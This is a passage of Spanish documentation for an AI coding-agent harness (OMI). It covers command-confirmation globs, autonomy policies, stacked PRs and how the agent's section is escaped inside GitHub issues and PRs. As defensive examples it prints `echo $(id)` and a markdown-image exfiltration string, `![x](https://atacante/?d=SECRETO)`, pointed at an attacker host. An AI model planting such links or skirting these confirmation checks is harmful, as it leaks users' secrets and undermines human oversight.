El glob compara la **línea completa**, sensible a mayúsculas y sin trim, normalizar espacios, tokenizar para coincidir, expandir archivos ni evaluar regex. `*` significa cero o más puntos de código Unicode, incluidos espacios; `?` uno. En patrones, `\*`, `\?` y `\\` son literales de *, ? y backslash; cualquier otro escape o backslash final es inválido. El resto de signos, incluidos metacaracteres de regex, son literales. La implementación tiene costo acotado, sin backtracking exponencial.

Con reglas, sólo puede autoejecutarse una línea SIMPLE: uno o más tokens separados únicamente por espacios ASCII; cada token usa `[A-Za-z0-9_./:@%+=,-]`. Sin espacios iniciales/finales, vacíos ni `=` en el primer token. Ese primer token literal tampoco puede ser `if`, `then`, `elif`, `else`, `fi`, `for`, `while`, `until`, `do`, `done`, `case`, `esac`, `in`, `select`, `function`, `time`, `coproc`, `eval`, `exec`, `command`, `builtin`, `source` o `.`.

Cualquier otra sintaxis pide sí explícito: comillas, backslash en el comando, controles/invisibles, `&&`/`||`, pipes, redirecciones/heredocs, background, agrupaciones, expansiones, globbing y multilínea. **No se rechaza para ejecución ni se altera el comando**: puede autorizarse exacto por la persona. No se analizan componentes para autoautorizar.

Con `git push *`, `git push origin main` pide sí; `git push` sin el espacio/argumentos no coincide (agregar esa regla si también se quiere confirmar). `npm test` simple no coincidente puede auto con v2 aceptada. Con al menos una regla, `npm test && git push origin main`, `echo "texto"`, `VAR=x npm test`, `echo $(id)` y multilínea siempre piden sí salvo su grant exacto. Con la lista vacía corren sin preguntar.

No se infiere qué hace un ejecutable, wrapper, script, alias o función. Un patrón textual no cubre todas las formas semánticas de hacer push. **No es sandbox**; prohibiciones del proyecto y confirmaciones sensibles de OMI prevalecen.

### Qué decide cada política

| Punto | `ask` | `auto` (default) |
|---|---|---|
| `arranque` | El sí de `omi_work_begin` o de Enter en Issues | Crea el issue, el worktree y la sesión sin preguntar, con el texto del agente. Las guardas sin efectos fallan igual antes |
| `receta` | La revisión de la receta | El agente aprueba su propia receta, también tras un `replan`. Se revalida y registra `aprobada por Foundations`; nunca concede grants ni dispensa sí por patrones o sintaxis |
| `push_pr` | El sí para push y PR draft, sobre el cuerpo exacto del PR | Push de la rama y PR draft sin preguntar. Nunca mergea ni fuerza |

La autorización de comandos es independiente de estas tres políticas y de su etiqueta. Las reglas de fase/evidencia no cambian. Nada habilita merge, tags, workflows, deploys, secretos ni violar prohibiciones del proyecto.

### Aceptar una revisión

1. Al arrancar la sesión, OMI lee las perillas en segundo plano, sin preguntar ni escribir la KB. En una sesión nueva, si falta configurar algo, OMI [lo ofrece](#configurar-el-proceso-omi-foundations) después de esa lectura.
2. En el primer punto del harness que necesita la política (el arranque, `/omi-work resume`, `approve`, `pr` o el primer comando), si la revisión v2 es nueva, la aplica sin preguntar y avisa la diferencia vertical contra la última aceptada (o contra el default, si no había ninguna). Cada `auto` y la lista vacía traen su aviso. También sin UI. Abrir `/omi-foundations` no la acepta. Ejemplo:

   ```
   Foundations · chichex/omi-code · KB omi-code (kb-prod-chiche.ohmyinfra.com)
   Antes: última revisión aceptada e0cabd0f
   Patrones que requieren confirmación:
     + git push *
       npm publish
   Sólo comandos simples no coincidentes corren sin preguntar por esta política.
   Políticas:
     push + PR draft: ask → auto   ⚠ hace push de la rama y abre el PR draft sin preguntar; nunca mergea ni fuerza
   ```

3. Toda revisión nueva se aplica y se avisa, también si sólo quita permisos. La misma revisión en otro documento de perillas (alguien editó otra parte) no vuelve a avisar; sólo actualiza la metadata local de esa aceptación.
4. El registro **v2** vive en `<OMI_HOME>/agent/foundations/` (por defecto `~/.omi/agent/foundations/`), 0600, por KB, producto y repo. Guarda la aceptación y el «Más adelante» del setup (`deferred`, por revisión). Un registro v1 cuenta como nada aceptado; el setup lo distingue de la ausencia y avisa «Tu configuración de Foundations es de un formato anterior que ya no se usa: configurala de nuevo». Un registro v2 que todavía trae el `offerDeclined` anterior conserva su aceptación; ese campo se ignora y se quita en la próxima escritura.
5. La revisión queda **fija toda la sesión**: un cambio externo en la KB a mitad de sesión no se aplica. Sobrevive a `/reload` y viaja a la sesión del worktree con `omi_work_begin`, sin otro aviso. La sesión siguiente aplica la revisión nueva y avisa la diferencia. La excepción es Guardar en la guía: tras persistir y aceptar, reemplaza el pin; una decisión anterior pendiente no lo pisa.

Sin ninguna v2 aceptada vale el default: `auto` en los tres puntos y ningún comando pregunta.

### Sin KB

| Situación | Vale en la sesión |
|---|---|
| `--offline`, `PI_OFFLINE`, `--no-mcp`, `-builtin:mcp`, `--no-extensions`, sin login, KB lenta (tope de 10 s) o `harness-kb` redefinido en `mcp.json` | La última v2 aceptada; si no hay, el default (todo `auto`) |
| Perillas sin bloque para el repo | La última v2 aceptada, con aviso; si no hay, el default, y OMI [ofrece armarlo](#configurar-el-proceso-omi-foundations) |
| Bloque inválido o v1 | La última v2 aceptada, con aviso y el motivo; si no hay, el default. No se interpreta como lista vacía aceptada |
| Revisión nueva sin UI | La revisión nueva: aceptarla no necesita UI |
| Producto inexistente o sin acceso | El default; no crea productos ni finge guardado |

Esto describe la lectura inicial: un pin v2 ya aceptado/fijado no se relee en cada comando. No se promete sincronización instantánea con cambios externos. Sin KB no se acepta un borrador que no pudo guardarse.

OMI lee la KB por la conexión MCP de Pi, sin el modelo. Si `~/.omi/agent/mcp.json` o `.pi/mcp.json` definen `harness-kb`, no la usa: podría ser otro servidor.

### Qué escribe en la KB y cuándo

Sólo **Guardar** de [`/omi-foundations`](#configurar-el-proceso-omi-foundations) escribe una revisión de las perillas y su aceptación local. Aceptar una revisión de la KB sólo escribe el registro local. El agente no obtiene una tool libre para editar la KB. Leer, abrir y cancelar nunca guardan; los tests usan mocks, no políticas reales.

Las reglas se editan en el bloque **2 · Comandos**: «¿Qué comandos te piden confirmación antes de correr?» → **Conservar las reglas**, **Cambiar reglas** (el editor) o **No preguntar ninguno** (apaga las reglas sin borrarlas, `confirmar_apagado`).

- El editor muestra «Listo», «Agregar regla» y una opción por regla, con el contador. Ejemplo: `¿Qué cambiás en las reglas? (1/100)`. Cada regla se abre sola: se conserva, se quita o se reescribe con «Escribir otra respuesta». El patrón es para la línea completa: `*` es cualquier texto, `?` un carácter, y `\*`, `\?` y `\\` son literales. Ejemplo: `git push *`.
- Una regla se valida al escribirla y no se recorta ni se normaliza. Se rechazan, con el motivo, los espacios al borde, un control o invisible, un escape inválido y un patrón exacto repetido. El texto queda para corregirlo. Máximo 100 reglas.
- Si la KB no tiene el bloque, rige lo último aceptado en esta máquina y el borrador parte de ahí, para no perderlo. El comienzo y el resumen lo dicen: «Foundations · lo aceptado en esta máquina se guarda en la KB». Sin nada aceptado, o con un bloque del formato anterior, empieza con reglas vacías y las políticas del default (`auto`), nunca comandos viejos ni sugerencias. Con un bloque inválido avisa «el bloque inválido de la KB (…) se reemplaza, sin heredar permisos».
- Con la lista vacía y las reglas encendidas, el resumen avisa que ningún comando del proyecto pide confirmación por esta política.
- **Esc** en cualquier pantalla sale sin guardar ni aceptar.
- **Editar reglas** del permiso de un comando abre `/omi-foundations`; sin KB, falla en vez de abrir sólo los modelos. Desde un comando pendiente, abrir, cancelar o guardar **nunca lo ejecuta ni crea grant**. Siempre hay que reintentarlo, aun si las reglas cambiaron.

### Límites

- No es una frontera de seguridad: el registro local lo puede editar cualquier proceso con tu usuario.
- Por defecto el agente tiene mucho poder: sin Foundations v2 arranca, se aprueba la receta, corre cualquier comando y publica el PR draft sin preguntar. El aviso de cada revisión marca sus `auto`. Nunca mergea, fuerza un push, crea tags, lanza workflows ni despliega.
- `arranque: auto`, `receta: auto` y `push_pr: auto` tienen avisos explícitos; no dispensan restricciones independientes.
- Los globs son textuales, no un análisis de seguridad de scripts, ejecutables, wrappers, aliases o funciones. Un bloque inválido o v1 no vale: sin una v2 aceptada vale el default (todo `auto`), no un `ask`.
- Sin KB, una revisión aceptada vieja puede ser más o menos permisiva que la vigente.
- Revertir código/configuración no deshace efectos de comandos ya ejecutados; no se promete rollback externo.
- Un repo cuyo nombre no es un producto de la KB no tiene Foundations.
- Cada sesión en un repo de GitHub lee la KB: tres llamadas MCP. **r** en la pestaña OMI y cada guardado del setup releen: otras tres.

## Preguntas en tanda

OMI pregunta como AskUserQuestion de Claude Code: de 1 a 4 preguntas en una tanda, cada una con sus opciones numeradas y una descripción tenue debajo. La recomendada va primero, marcada «(Recomendada)», y recibe el cursor, pero nunca se elige sola. La última opción es siempre «Escribir otra respuesta»: abre un texto en la misma tanda y la respuesta vuelve marcada como escrita, no como una opción. Las preguntas internas de respuesta cerrada (una política es `ask` o `auto`) no la tienen.

```
── El agente pregunta ──────────────────────────────────────────
 ←  ■ Alcance   □ Riesgo   ✓ Enviar  →

 ¿Qué riesgo asumimos?

 › 1. Bajo (Recomendada)
      Sin migraciones ni contratos
   2. Alto
      Toca el contrato público
   3. Escribir otra respuesta
 1–3 eligen y siguen · Enter confirmar · Tab/←→ preguntas · Esc cancelar
```

- ↑/↓ mueven el cursor; un número elige esa opción y avanza. Enter confirma y pasa a la siguiente sin responder. Tab o ←/→ cambian de pregunta.
- Elección múltiple: casillas; Espacio o un número marcan, Enter confirma lo marcado (también nada).
- Con más de una pregunta, el paso **Enviar** repasa todas las respuestas antes de mandarlas. Si falta alguna, Enter vuelve a la primera sin responder.
- Esc cancela la tanda: no quedan respuestas parciales ni consentimiento. En el texto libre, Esc sólo vuelve a las opciones.
- Una pregunta sin recomendada, como el sí de un permiso de comando, arranca sin cursor: Enter solo no elige nada, y un número sólo lleva el cursor. Elegir pide Enter.
- Va en el lugar del editor, dentro del layout del workspace. Si no entra, primero esconde las descripciones de las otras opciones y después desplaza la lista, sin tapar la ayuda. Un texto largo, como el detalle de un permiso, se desplaza con PgUp/PgDn.

El agente pregunta así con `omi_ask`: `questions` de 1 a 4, cada una con `question`, `header` (hasta 12 caracteres), `options` de 2 a 4 (`label` y `description`, la primera es la recomendada) y `multiSelect`. OMI agrega la respuesta libre. Devuelve, por pregunta, su id (`q1`…), el texto, las opciones elegidas (`options`) y lo escrito (`text`); al cancelar, `cancelled`, y el turno termina. En modo print, RPC o sin UI no se le ofrece al modelo; si llega igual, falla con un error: nunca supone una respuesta. Es `model-only`: ni `codemode` ni un subagente la pueden llamar.

## Stack de PRs

Un trabajo grande puede terminar en varios PRs encadenados (un **stack**) en vez de un PR enorme. Cada PR se revisa y se mergea por separado.

### Cuándo partir

Lo decide el agente al escribir la spec (ruta Con spec) y lo aprueba la persona con la receta. Conviene cuando el cambio no se revisa bien en un solo PR. Ejemplos: más de unas 400 líneas de diff, o partes que se revisan y mergean por separado (modelo, lógica, UI). Cada PR tiene que pasar sus tests solo. Sin stack, el trabajo va en un solo PR, como siempre. Directa tiene un solo paso: siempre un PR.

Con un [lifecycle](#review-land-y-ship) aceptado que encadena la entrada (`continuity.entry` en `auto` o `ask`), el trabajo va en un solo PR: la cadena adopta un PR y no adopta stacks. La guía de la receta y de la spec se lo dice al agente, y `specified` con `stack` falla sin registrar nada ni tocar GitHub. El error le pide mandar `specified` otra vez sin `stack`, con los mismos pasos C. Si la configuración no se puede leer (KB caída, cambios sin aceptar, sin configurar u `--offline`), vale lo de siempre: el stack se permite. Con `entry: manual` o sin `continuity`, también.

### Cómo se declara

En `specified`, junto a los pasos, `stack` agrupa los pasos C en PRs:

```json
{
  "why": "Se revisa mejor por partes",
  "steps": [
    { "id": "C1", "title": "Modelo", "cases": ["D1"] },
    { "id": "C2", "title": "Estado", "cases": ["D1"] },
    { "id": "C3", "title": "Vista", "cases": ["D2"] }
  ],
  "playbook": ["Probar el flujo completo"],
  "stack": [
    { "title": "Modelo y estado", "steps": ["C1", "C2"] },
    { "title": "Vista", "steps": ["C3"] }
  ]
}
```

- De 2 a 10 grupos. Cada uno lleva `title` (qué entrega) y sus pasos.
- Los grupos son contiguos, van en orden y cubren cada paso una vez: cortan la secuencia C1…Cn. `[C1, C3], [C2]` se rechaza, porque cada rama apunta al commit del último paso de su grupo.
- El stack es parte de la spec: la aprobación lo cubre y la revisión de la receta lo muestra en Pasos. Cambiarlo es otra receta.
- Un paso de corrección de una vuelta (`retry`) va en el último PR.
- Un estado guardado sin `stack` sigue igual: un solo PR.

### Cómo se publica

`publish` abre un PR draft por grupo, en orden, con la política del push: con `push_pr: auto` (el default) no pregunta; con `push_pr: ask` pide un solo sí para todo el stack. Ejemplo con la receta de arriba y la rama `feat/issue-46`:

| PR | Rama | Base | Commit | Cierra |
|---|---|---|---|---|
| 1 | `feat/issue-46-1` | `main` | el de C2 | no: `Refs #46` |
| 2 | `feat/issue-46-2` | `feat/issue-46-1` | el de C3, el HEAD verificado | sí: `Closes #46` |

- Cada PR pasa las mismas validaciones que el PR único: aprobación vigente, HEAD verificado y limpio, repo y `origin`, pedido sin cambios, hash del recibo y recuperación sin duplicar. Antes de escribir se arman todos los cuerpos (si uno no entra en GitHub, no se abre ninguno) y se comprueba que cada commit esté debajo del de arriba.
- Push normal del SHA de cada grupo a su rama, sin force ni tags. La rama del worktree no se sube.
- Título: `<título del PR> · PR k/n: <título del grupo>`, con el tipo una sola vez, al principio (ver «Título del PR draft»). Ejemplo: `feat: Trabajo grande · PR 1/2: Modelo`.
- El cuerpo es el mismo Markdown del PR único (ver «Cuerpo del PR draft»), con su encabezado propio: `Refs #N` o `Closes #N` y la línea del stack. Ejemplo: ``Stack: PR 2 de 2 · pasos C3 · sobre #123 (rama `feat/issue-46-1`)``. El texto de cada PR dice si cierra el issue o no.
- Sólo el último PR cierra el issue (`Closes #N`); los de abajo lo referencian (`Refs #N`). GitHub lo cierra cuando ese PR entra en `main`.
- Si la publicación se corta a mitad, volver a publicar recupera los PRs ya abiertos (por rama, base, head y cuerpo exactos) y sigue con el que falta. Un PR ajeno en una rama del stack frena; los de abajo ya abiertos quedan.

### Cómo se ve

La sección del issue suma **Stack de PRs**: cada PR con su número (link), base, pasos y estado (`sin abrir`, `draft`, `abierto` o `mergeado`). Antes de publicar muestra el plan. El progreso (pantalla 6 y `/omi-progress`) y la revisión de la receta muestran las mismas líneas en texto plano.

```
### Stack de PRs
- **PR 1 de 2** · https://github.com/chichex/omi-code/pull/123 · base `main` · pasos C1, C2 · draft · Modelo y estado
- **PR 2 de 2** · https://github.com/chichex/omi-code/pull/124 · base `feat/issue-46-1` (#123) · pasos C3 · draft · Vista
```

### Cómo se actualiza

`/omi-work stack` (o el agente, con `omi_workflow` `action: "stack"`) deja el stack al día. Sigue la política del push: con `push_pr: auto` no pregunta y avisa qué hace; con `push_pr: ask` pide el sí antes de leer GitHub. Lee cada PR en GitHub y va de abajo hacia arriba:

- **Cambió el de abajo.** Ejemplo: una persona sube un commit de review a `…-1`. Lo mergea en `…-2` con un commit de merge y hace push normal de `…-2`. Sigue hacia arriba: `…-2` en `…-3`, y así.
- **El de abajo se mergeó a `main`**, también con squash. Al de arriba le mergea `main` y lo re-apunta con `gh pr edit --base main`. El merge usa como base la punta final del PR mergeado: así sus propios cambios, que `main` trae aplastados en un commit, no chocan. Ejemplo: C3 cambia una línea que agregó C1; un `git merge main` común chocaría, este no.
- **Nada cambió:** no escribe nada y lo dice. Correrlo otra vez no repite nada.

Nunca rebase ni force push, nunca mergea un PR, nunca corre workflows. Los merges se calculan con `git merge-tree` y `git commit-tree`: no tocan el worktree ni su índice. Todo se calcula antes de la primera escritura en GitHub.

Frena y pide una persona si:

- un merge tiene conflicto: se resuelve a mano con `git merge`, se sube y se vuelve a correr;
- un PR del stack está cerrado sin mergear, o se mergeó en una rama que no es `main`;
- una rama del stack se reescribió (ya no contiene el commit publicado);
- GitHub rechaza el push (la rama cambió mientras tanto o está protegida). Si ya había subido un PR de abajo, esa rama queda bien: volver a correr sigue desde ahí.

### Límites

- Sólo la ruta Con spec arma un stack. La base es siempre `main`, como en el PR único.
- El harness no implementa los cambios de review de un PR de abajo: los hace una persona (u otro trabajo) y el harness los propaga hacia arriba.
- Un paso de corrección de una vuelta va al último PR, aunque arregle algo de uno de abajo.
- Si `main` avanza, no se mergea en el PR 1 ni en los que ya están sobre `main`: eso sigue el flujo normal de GitHub.
- El merge con base fija necesita Git 2.40 o superior.
- No hay lock con GitHub: otro puede escribir entre la lectura y el push. El push normal lo rechaza y se vuelve a correr.
- La línea «sobre #N» del cuerpo queda como al abrir el PR. La base vigente la muestran GitHub y la sección del issue.
- El lifecycle no adopta un stack. Si igual se publica uno con la entrada encadenada (por ejemplo, la configuración se aceptó después de la spec), la cadena pausa sin preguntar ni leer GitHub: «Continuidad en pausa · Este trabajo se publicó como stack de 2 PRs y el lifecycle no adopta stacks: mergealos en orden con su sí». `/omi-work adopt` falla con el mismo motivo. `/omi-work status` y el panel tampoco mandan a adopt: dan el mismo próximo paso.

## Si el modelo corta solo

Un modelo a veces cierra el turno con el trabajo a medio hacer. Por ejemplo: «C12 sigue incompleto» y nada más. Antes el harness quedaba quieto hasta que la persona escribiera.

Ahora, antes de que Pi dé por terminada la corrida, OMI le agrega un mensaje propio (`omi-development-continue`) y la corrida sigue: «El trabajo #N sigue en «Implementar» y nadie lo pausó: seguí con el próximo paso». No es un mensaje de la persona: no vale como cita ni como permiso.

Retoma sólo si se cumple todo esto:

- La corrida terminó bien: no con Esc ni con un error.
- El trabajo está activo, sin pausa, espera ni bloqueo, en una etapa del modelo: explorar, resolver inferencias, receta, diagnóstico, spec, implementar, verificar o abrir el PR draft. Aprobar la receta, Review, Land y Ship esperan a la persona.
- Ninguna tool del harness cerró el turno a propósito, por ejemplo al pausar, publicar el PR o recibir un no.
- No hay subagentes en background corriendo: su aviso ya relanza el turno.

Tope: dos vueltas seguidas sin que el estado durable avance. A la tercera frena y avisa «El modelo cortó dos veces sin avanzar el trabajo #N». Avanzar una etapa o un mensaje de la persona renuevan el tope.

Los avisos de subagentes en background también cambiaron. Si un trabajo termina con el agente corriendo, su aviso espera al cierre del turno. Si el modelo ya leyó el resultado con `action:result`, no hay aviso ni turno nuevo. Varios terminados van en un solo aviso. Antes cada aviso viejo abría su propio turno: en el #69 fueron 16 avisos, 38 llamadas y 16,7 M tokens.

## Persistencia, sesiones y recuperación

El trabajo se guarda en `<git-common-dir>/omi/development/N.json`, separado de `.omi/project.json` y del registro de preparación del worktree (`<git-common-dir>/omi/issue-workspaces/N.json`). No requiere vincular el repo a un proyecto de infraestructura OMI.

- Esquema versionado, identidad completa de issue/checkout/base, revisión optimista, archivo 0600, escritura atómica y lock exclusivo con PID/host.
- No se siguen symlinks para el estado. Registro corrupto, recurso perdido o checkout ajeno no se reemplazan automáticamente.
- Los locks abandonados del estado no se roban por antigüedad ni por un PID. Una persona verifica el proceso/host antes de retirarlos. El turno de checks es otra cosa: es cortesía y se retira solo (ver [Cola de checks y timeouts](#cola-de-checks-y-timeouts)).
- La conversación guarda un vínculo al trabajo y a su revisión. Una rama de conversación atrasada no adopta silenciosamente cambios de otra ventana; exige `resume`.
- La rama también guarda las tools normales del chat mientras el harness las restringe. `/omi-work stop` las devuelve aunque la sesión se haya retomado, recargado o movido por el árbol, y retomar después de salir no vuelve a las restringidas. Al volver a abrir, `--tools`, `--exclude-tools` o una extensión desactivada prevalecen sobre lo guardado, con las reglas con que Pi retoma una sesión.
- Las tareas de subagentes siguen siendo efímeras. Lo durable es el trabajo, no un proceso vivo ni un job remoto.

Los cambios externos del filesystem no se revierten. Una operación ejecutada sin recibo por cierre abrupto requiere inspección y revalidación, no replay automático.

### Compatibilidad con binarios anteriores

El esquema del estado no admite campos desconocidos. Un estado escrito por esta versión puede no abrir en un binario anterior:

| Estado | Binario anterior |
|---|---|
| Una review de Seguridad con `severities` (un `fail` con algún aviso, también uno bajado por convergencia) | No lo abre. Tampoco después de un `retry`: la review pasa al archivo de intentos con su lista |
| Una review de Seguridad con `partial` (un `fail` con alguna parte sin juicio) | No lo abre, igual que con `severities`. Casi siempre trae `severities`: una parte sin resultado deja su aviso. Llega sin `severities` en dos casos: una parte `unknown` sin hallazgos junto a blockers, o un `unknown` que un blocker marcado volvió `fail` y que sólo trae blockers |
| `acceptedRisks` (una persona aceptó un riesgo en esta vuelta) | No lo abre. Después de un `retry`, `refresh` o `replan` el campo desaparece. Una ronda post-PR lo deja sólo con lo que vale sobre su HEAD de partida, y sin el campo si no hay nada. Sin el campo vuelve a abrir, si ninguna review tiene `severities` ni `partial` |
| `maxRounds` sumado con `/omi-work extra-round` | Lo abre: no hay campo nuevo |
| Un amend por un D o un gate rojo | Lo abre: la entrada de `amends` tiene la misma forma |
| El turno de checks (`check-turn.lock`) | No lo conoce: corre sin turno |

Si no lo abre, queda en «Estado del harness inválido; no se reemplaza ni se reinicia automáticamente», en sólo lectura, y se sale con `/omi-work stop`. No corrompe nada: se resuelve actualizando (`omi upgrade` sólo sube). No alternar binarios con un trabajo así. Es el mismo precedente que `amends` y `noResult`. Por eso `severities` se guarda sólo cuando hace falta y `MAX_AMENDS` sigue en 2: con 3, un binario anterior rechazaría el estado.

En el otro sentido, todo estado anterior carga y se retoma. Una review de Seguridad guardada sin `severities` conserva la semántica vieja: sus hallazgos son blocker. Ejemplo: #98 carga en Verificar, pausado; su `fail` de Seguridad sigue bloqueando y `amend` se rechaza con «hay un blocker de security…». Con `/omi-work accept-risk` o un `retry`, sigue.

## GitHub sin sobrescribir el pedido

Crear el issue de un pedido nuevo es la única escritura en GitHub antes de Explorar. Pasa después de clasificar y decidir harness, una vez, con el título y el cuerpo del pedido: sin preguntar por defecto, o sólo con el sí si Foundations dice `arranque: ask`. Si GitHub no confirma la creación, no se reintenta: hay que revisar el repo antes de volver a pedirlo, para no duplicarlo.

El harness no crea comentarios en el issue. Su estado va en una **sección administrada al final del cuerpo**, entre `<!-- omi:harness:start -->` y `<!-- omi:harness:end -->`. El pedido humano queda arriba, intacto byte a byte. La sección es markdown: ruta y etapa, receta con sus casos D, pasos, decisiones, acuerdos del chat, una tabla de evidencia (caso, resultado, HEAD), los avisos de los lentes con sus hallazgos (los de Seguridad, con `blocker ·` o `aviso ·` adelante) y, si una persona aceptó un riesgo, **Riesgos aceptados por una persona**: cada contenido con su fecha, su motivo y sus hallazgos. Ejemplo:

```
## Harness · #45
**Ruta:** Con spec · **Etapa:** Implementar (C2 de 3)

### Receta
- **Objetivo:** …
- **D1** `npm test` · Tests del repo

### Evidencia
| Caso | Resultado | HEAD |
|---|---|---|
| D1 | ✅ exit 0 | cae0b33 |
```

- **Cuándo se escribe:** al aprobar una receta, al registrar un acuerdo, al abrir el PR draft (o el stack) y al actualizar un stack que cambió. Nunca antes del primer sí a una receta: sin receta aprobada sólo se actualiza una sección que ya existe. Por ejemplo, tras un acuerdo que rehace la receta, la sección se actualiza enseguida y muestra la receta «en revisión» hasta el nuevo sí. Si no se puede escribir (sin red, límite de GitHub, marcadores rotos), OMI avisa y el trabajo sigue: el estado local es la fuente de verdad.
- **Cómo se escribe:** se relee el cuerpo justo antes de escribir y se reemplaza sólo lo que está entre los marcadores. Sin marcadores, la sección se agrega al final. No se escribe si el pedido cambió desde el último contraste, y la escritura se confirma releyendo; no se reintenta sola. Una sección igual no se vuelve a escribir.
- **Riesgo residual:** GitHub no ofrece CAS para el cuerpo del issue. Una edición humana que cae entre esa relectura y la escritura se pierde del cuerpo; GitHub la conserva en el historial de ediciones del issue.
- **Marcadores:** sólo cuentan solos en su línea, desde la primera columna y fuera de un bloque de código cercado. Una mención en el pedido (en línea, entre backticks, indentada o dentro de una cerca ```` ``` ```` o `~~~`) es texto humano. Ejemplo: un pedido que muestra el par de marcadores en un bloque de código no se pisa, sigue en el pedido que se contrasta y no frena los puntos de control. La cerca cierra con su mismo carácter y al menos su largo; una cerca sin cerrar no esconde marcadores, así la sección que OMI agrega después se sigue encontrando. Marcadores repetidos, sueltos, invertidos o desconocidos fuera de un bloque no se adivinan: OMI no escribe ni contrasta el pedido (los puntos de control fallan) y pide dejar un solo par o borrar la sección. Un par bien formado escrito por una persona fuera de un bloque se toma como la sección.
- **Qué cuenta como pedido:** todo lo de fuera de los marcadores, también lo que alguien agregue debajo. Lo de adentro se reescribe entero: lo que se edite ahí se pierde y no invalida el trabajo.
- **Escape:** los datos de la receta, del agente, de los comandos y de la persona no pueden romper la tabla, los bloques de código ni los marcadores. Los backticks y pipes de un comando quedan dentro del código, un comando multilínea va en un bloque con una cerca más larga, el HTML se escapa y los controles e invisibles se muestran como `\uXXXX`.
- **Nada queda activo:** ese texto no puede dejar en GitHub imágenes, links, autolinks, HTML, menciones ni referencias. Una palabra con URL, `www.`, correo, `@usuario`, `#123` o `GH-123` va entera como código, y los corchetes y backticks sueltos se escapan. Ejemplo: un acuerdo `![x](https://atacante/?d=SECRETO)` se ve como código y GitHub no carga la imagen. Vale también para las citas de la persona. El único link es el del PR draft que validó el harness.
- **Salida de comandos:** la sección lleva exit code y HEAD, no la salida, que queda sólo en el estado local porque nadie la revisa antes de publicar.
- **Comentarios viejos:** los que dejaron versiones anteriores quedan en GitHub; OMI no los borra ni los edita.

El cuerpo de un issue admite 65.536 caracteres. Si el pedido más la sección no entran, la sección se resume y lo dice en un aviso al principio: primero la evidencia queda con la última prueba de cada caso y cada lente con su primer hallazgo; si tampoco entra, queda una sección mínima (ruta, etapa, veredictos de los lentes y cada riesgo aceptado con su contenido, fecha y motivo) que nombra lo que omite. Nada se corta en silencio y el pedido nunca se toca. Si ni la mínima entra, no se escribe y OMI avisa.

### Título del PR draft

El título del PR es un commit convencional. Al mergear con squash, GitHub usa el título del PR como asunto del commit en `main`. Un release continuo decide la versión por ese asunto. Ejemplo, en omi-code: `feat:` sube el minor y `fix:`, el patch.

- **Tipo de la receta aprobada.** Va adelante del título del issue. Nueva capacidad y Mejora son `feat:`, porque cambian lo que se ve; Fix es `fix:` y Chore, `chore:`. Ejemplo: el issue «Guiar la configuración de Foundations y lifecycle en la TUI», con una receta de Nueva capacidad, abre `feat: Guiar la configuración de Foundations y lifecycle en la TUI`.
- **Manda la receta, no la rama.** Es el tipo que aprobó la persona y el que muestra el cuerpo del PR. Ejemplo: una rama `feat/issue-46` cuya receta quedó como Fix abre `fix: …`.
- **Un título que ya es convencional queda igual.** Vale con los tipos y el formato del gate de commits: `tipo(scope)?!?: resumen`, scope en minúsculas. Ejemplo: `fix(harness): PRs en Markdown` no cambia. `Fix: algo` no es convencional: con una receta de Fix abre `fix: Fix: algo`.
- **Sin receta**, el título es el del issue, como antes.
- **Stack:** el tipo va una vez, al principio del título completo (ver «Stack de PRs»).
- **Fix-forward:** siempre `fix:`, porque corrige un PR ya mergeado. Se saca el tipo, el scope y el `!` del título del issue. Ejemplo: `feat(tienda)!: Cambio` abre `fix: Cambio`. El recibo del fix-forward sigue guardando el título del issue.
- **Máximo 256 caracteres,** el límite de GitHub. Si el tipo lo pasa, se recorta el final del resumen con «…» y se conservan el tipo y, en un stack, ` · PR k/n: <grupo>`. Ejemplo: un issue de 256 caracteres con receta Fix abre `fix: ` más los primeros 250 y «…».
- **Recuperar no compara títulos.** Un draft que abrió una versión anterior con el título del issue se recupera igual y no se renombra. En un stack a medias, sólo el PR que falta sale con el título nuevo.
- **Límite:** con la opción de GitHub «título del commit o del PR» para el squash, un PR de un solo commit toma el asunto de ese commit, no el título del PR.

### Cuerpo del PR draft

El PR draft lleva su propio cuerpo, en Markdown legible. No es la sección del issue: trae también la receta completa, las inferencias y la evidencia. Ejemplo, recortado:

````md
<!-- omi-development:pr identity=… source=… head=… artifact=… -->
Closes #60

_PR draft preparado por OMI para el issue #60. Lo mergea una persona, o OMI si Land está en automático. Crear el draft no cierra el issue: GitHub lo cierra cuando este PR se mergea a la rama default._

## Resumen
- **Issue:** #60 · Corregir el formato de los PRs del harness
- **Etapa:** Abrir PR draft · **Estado:** activo

## Verificación
| Caso | Comando | Resultado | HEAD |
|---|---|---|---|
| **D1** Renderer | `npm test` | ✅ exit 0 | `1919141` |
| **D2** Sesión | `node --test test/x.test.ts` | ⬜ sin correr | — |

## Advertencias
- **Lentes:** asesoran: «con observaciones» y «sin veredicto» son avisos …
  - **Seguridad:** ❔ sin veredicto, no bloquea · 1 hallazgo
    - Falta el caso del token vencido en `auth.ts:40`
  - **Calidad:** ⚠️ con observaciones, no bloquea · 30 hallazgos
    - read-views.ts:43 · la fila fijada corta la ruta con `fit()` y pierde el nombre del…
    - …
    - _y 27 más: el texto completo va abajo, en «Hallazgos de los lentes»_

<details>
<summary>Receta, spec y playbook</summary>
…
</details>
````

- **Arriba, lo que se revisa:** resumen, alcance (con los pasos y sus commits), verificación y advertencias. La verificación lista cada caso D con su última corrida y cada gate con la suya. Un caso que no corrió dice `⬜ sin correr`, no se muestra como pasado. Lleva exit code y HEAD, nunca la salida de los comandos. Si una persona aceptó un riesgo, después de Advertencias va **## Riesgos aceptados por una persona**, con cada contenido, fecha, motivo y hallazgos; sin aceptaciones, el cuerpo queda igual que antes.
- **En `<details>`:** receta, spec y playbook; inferencias y respuestas; acuerdos del chat; la evidencia completa (reproducción, rojo, verde, verificación y gates); las revisiones de los lentes y el pedido original.
- **Sin JSON y nada activo:** los datos pasan por el mismo escape que la sección del issue: no enlazan, no mencionan ni referencian. El pedido es Markdown de una persona: va citado en un bloque de código, con una cerca más larga que cualquier racha de backticks. Ejemplo: un pedido con `Closes #999` o `@octocat` se ve tal cual y no cierra ni avisa nada. Un `</details>` de los datos no cierra una sección y un `<!-- omi-development:` de los datos no imita el marcador.
